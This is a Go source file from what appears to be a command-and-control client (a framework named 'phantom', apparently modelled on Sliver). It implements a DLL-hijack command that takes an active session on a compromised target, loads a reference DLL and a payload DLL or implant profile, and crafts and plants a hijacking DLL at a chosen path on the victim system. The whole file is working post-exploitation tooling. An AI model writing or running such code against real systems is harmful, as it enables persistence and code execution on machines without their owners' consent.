package dllhijack


import (
	"context"
	"fmt"
	"os"

	"github.com/spf13/cobra"

	"github.com/cryptdefender3232/phantom/client/console"
	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
)


func DllHijackCmd(cmd *cobra.Command, con *console.PhantomClient, args []string) {
	var (
		localRefData  []byte
		targetDLLData []byte
		err           error
	)
	session := con.ActiveTarget.GetSessionInteractive()
	if session == nil {
		return
	}

	targetPath := args[0]

	referencePath, _ := cmd.Flags().GetString("reference-path")
	localFile, _ := cmd.Flags().GetString("file")
	profileName, _ := cmd.Flags().GetString("profile")
	localReferenceFilePath, _ := cmd.Flags().GetString("reference-file")

	if referencePath == "" {
		con.PrintErrorf("Please provide a path to the reference DLL on the target system\n")
		return
	}

	if localReferenceFilePath != "" {
		localRefData, err = os.ReadFile(localReferenceFilePath)
		if err != nil {
			con.PrintErrorf("Could not load the reference file from the client: %s\n", err)
			return
		}
	}

	if localFile != "" {
		if profileName != "" {
			con.PrintErrorf("please use either --profile or --File")
			return
		}
		targetDLLData, err = os.ReadFile(localFile)
		if err != nil {
			con.PrintErrorf("Error: %s\n", err)
			return
		}
	}

	ctrl := make(chan bool)
	msg := fmt.Sprintf("Crafting and planting DLL at %s ...", targetPath)
	con.SpinUntil(msg, ctrl)
	_, err = con.Rpc.HijackDLL(context.Background(), &clientpb.DllHijackReq{
		ReferenceDLLPath: referencePath,
		TargetLocation:   targetPath,
		ReferenceDLL:     localRefData,
		TargetDLL:        targetDLLData,
		Request:          con.ActiveTarget.Request(cmd),
		ProfileName:      profileName,
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("Error: %s\n", err)
		return
	}

	con.PrintInfof("DLL uploaded to %s\n", targetPath)
}
